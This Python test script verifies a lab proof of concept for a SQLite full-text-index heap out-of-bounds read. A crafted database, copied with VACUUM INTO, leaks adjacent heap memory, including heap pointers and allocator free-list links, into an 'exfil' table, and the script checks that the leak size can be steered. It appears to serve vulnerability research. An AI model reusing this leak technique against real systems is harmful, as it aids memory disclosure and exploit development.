#!/usr/bin/env python3
"""verify.py -- assertions for the leak154742-steer run_all.sh (lab only).

Usage: verify.py <workdir>
Expects in <workdir>: harness_dbg, harness_plain, sqlite3_cli, ra_log.db, ra_log.trace,
ra_xz.db, ra_xz.trace (produced by run_all.sh).
"""
import os
import re
import subprocess
import sys

W = sys.argv[1]
HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CLI = os.path.join(W, "sqlite3_cli")
HDBG = os.path.join(W, "harness_dbg")
HPLAIN = os.path.join(W, "harness_plain")
PY = sys.executable

fails = []


def ok(cond, msg):
    print(("  ok   " if cond else "  FAIL ") + msg)
    if not cond:
        fails.append(msg)


def block(out_db, bid):
    r = subprocess.run([CLI, out_db, "SELECT hex(block) FROM exfil WHERE id=%d;" % bid],
                       capture_output=True, text=True)
    hx = r.stdout.strip().splitlines()
    return bytes.fromhex(hx[0]) if hx else b""


# ---------------------------------------------------------------- T1: glibc
print("== T1 glibc heap (alloc=log): trace + leaked block")
tr = open(os.path.join(W, "ra_log.trace"), errors="replace").read()
m = re.search(r"\[OOB\] entry=(0x[0-9a-f]+) nAlloc=128 nData=59 doff=51 nDoclist=8 iOff=6 "
              r"nPos=128 bDel=0 nCopy=130 src=(0x[0-9a-f]+) end=(0x[0-9a-f]+) over=59", tr)
ok(m is not None, "[OOB] line: nAlloc=128 nData=59 nDoclist=8 nPos=128 bDel=0 nCopy=130 over=59")
if m:
    entry = int(m.group(1), 16); src = int(m.group(2), 16); end = int(m.group(3), 16)
    ok(src - entry == 57 and end - entry == 128, "src = entry+57 (end of doclist), end = entry+128 (nAlloc)")
ok("[SEAL] p=" in tr and re.search(r"\[SEAL\] p=0x[0-9a-f]+ nData=56 iSz=55 bDel=1 ", tr) is not None,
   "[SEAL] the delete marker is sealed with bDel=1 (nData=56 iSz=55)")
ok(re.search(r"\[W\] p=0x[0-9a-f]+ rowid=3 iCol=-1 iPos=0 tok=aa nData=56 iRow=3 iSz=55 bDel=1 ", tr) is not None,
   "[W] delete rowid=3 tok=aa -> bDel=1")
ok(re.search(r"\[W\] p=0x[0-9a-f]+ rowid=3 iCol=0 iPos=254 tok=aa nData=59 iRow=3 iSz=0 bDel=0 ", tr) is not None,
   "[W] last token aa at iPos=254 -> nData=59 (the 2-byte varint 82 00 = 254+2)")
ok(re.search(r"\[HASH\] new p=0x[0-9a-f]+ nAlloc=128 tok=2 key=48", tr) is not None, "[HASH] 128-byte entry")
b = block(os.path.join(W, "ra_log.db"), 274877906945)
ok(len(b) == 411, "exfil block 274877906945 = 411 bytes (got %d)" % len(b))
ok(b[0x12:0x14] == b"\x82\x00", "block[0x12] = 82 00 (copy starts with the size varint, value 256 -> nPos 128)")
ok("[DUMP] entry[0..nAlloc]=" in tr and "3061610202030101028200" in tr,
   "[DUMP] entry hex shows key 0aa + doclist 02 02 03 01 01 02 82 00 (the copy starts at the 82 00)")
copy1 = b[0x12:0x12 + 130]
ptrs = [int.from_bytes(copy1[i:i + 8], "little") for i in range(0, len(copy1) - 7)]
ptrs = [v for v in ptrs if 0x400000000000 <= v < 0x700000000000 and v % 16 == 0]
ok(len(ptrs) >= 2, "leaked copy contains >=2 aligned heap-pointer-like values (%d: %s)"
   % (len(ptrs), [hex(v) for v in ptrs[:4]]))

# ---------------------------------------------------------------- T2: XZone model
print("== T2 XZone model (alloc=xz: tiny chunks 16 KiB, bzero on free): trace + leaked block")
tr2 = open(os.path.join(W, "ra_xz.trace"), errors="replace").read()
ok(re.search(r"\[OOB\] entry=0x[0-9a-f]+ nAlloc=128 nData=59 doff=51 nDoclist=8 iOff=6 "
             r"nPos=128 bDel=0 nCopy=130 src=0x[0-9a-f]+ end=0x[0-9a-f]+ over=59", tr2) is not None,
   "[OOB] same shape under the XZone model (over=59)")
b2 = block(os.path.join(W, "ra_xz.db"), 274877906945)
ok(len(b2) == 411, "exfil block = 411 bytes")
copy = b2[0x12:0x12 + 130]
ok(copy[:2] == b"\x82\x00", "copy = 82 00 + ...")
ok(all(x == 0 for x in copy[2:71]), "copy[2..71) = 69 zero bytes (entry slack: block was zeroed on free)")
ok(any(copy[71:87]), "copy[71..87) = the next 128-byte block's first 16 bytes (free-list link + cookie)")
link = int.from_bytes(copy[71:79], "little")
m3a = re.search(r"\[OOB\] entry=(0x[0-9a-f]+)", tr2)
entry2 = int(m3a.group(1), 16) if m3a else 0
ok(0x1000 < link < 0x800000000000 and (link - entry2) % 128 == 0 and 0 < link - entry2 < 16384,
   "link pointer in the same 128-bin chunk: 0x%x (entry 0x%x, delta 0x%x)" % (link, entry2, link - entry2))
ok(all(x == 0 for x in copy[87:130]), "copy[87..130) = rest of the neighbour block (zeros)")

# ---------------------------------------------------------------- T3: steering
print("== T3 length steering, multi-leak, double VACUUM")
sys.path.insert(0, HERE)
os.environ["SQLITE355"] = CLI
import exp_len as E  # noqa: E402
E.HARNESS = HPLAIN
E.SQLITE = CLI
E.WORK = os.path.join(W, "ra_steer")
os.makedirs(E.WORK, exist_ok=True)
for nx, want in [(253, 411), (509, 795), (1021, 1563)]:
    out = os.path.join(E.WORK, "v_%d_1_out.db" % nx)
    db = os.path.join(E.WORK, "v_%d_1.db" % nx)
    for f in (out, out + "-journal"):
        if os.path.exists(f):
            os.remove(f)
    subprocess.run(["sh", os.path.join(HERE, "pocs", "build_variant.sh"), db, str(nx), "1"],
                   check=True, stdout=subprocess.DEVNULL)
    subprocess.run([HPLAIN, "vac", "log", db, out], capture_output=True)
    b3 = block(out, 274877906945)
    ok(len(b3) == want, "n_x=%d -> block %d bytes (got %d)" % (nx, want, len(b3)))
# multi-leak: 2 rows in src -> 2 trigger firings -> 2 segments leaked
out2 = os.path.join(E.WORK, "v_253_2_out.db")
db2 = os.path.join(E.WORK, "v_253_2.db")
for f in (out2, out2 + "-journal"):
    if os.path.exists(f):
        os.remove(f)
subprocess.run(["sh", os.path.join(HERE, "pocs", "build_variant.sh"), db2, "253", "2"],
               check=True, stdout=subprocess.DEVNULL)
subprocess.run([HPLAIN, "vac", "log", db2, out2], capture_output=True)
r = subprocess.run([CLI, out2, "SELECT id||'|'||length(block) FROM exfil;"], capture_output=True, text=True)
rows = r.stdout.strip().splitlines()
ok(rows.count("274877906945|411") == 2, "n_src=2: id 274877906945|411 twice")
ok(rows.count("549755813889|411") == 1, "n_src=2: a 2nd leaked segment 549755813889|411")
# double VACUUM on the same source DB
outs = []
for k in (1, 2):
    o = os.path.join(W, "ra_dv%d.db" % k)
    if os.path.exists(o):
        os.remove(o)
    subprocess.run([CLI, "file:%s?mode=ro" % os.path.join(HERE, "pocs", "trig154742.db"),
                    "PRAGMA trusted_schema=ON; VACUUM main INTO '%s';" % o],
                   capture_output=True, text=True)
    rr = subprocess.run([CLI, o, "SELECT count(*)||'|'||max(length(block)) FROM exfil;"],
                        capture_output=True, text=True)
    outs.append(rr.stdout.strip())
ok(outs == ["4|411", "4|411"], "double VACUUM: both outputs exfil count|maxlen = 4|411 (got %s)" % outs)

print()
if fails:
    print("verify: %d FAIL" % len(fails))
    sys.exit(1)
print("verify: ALL OK")
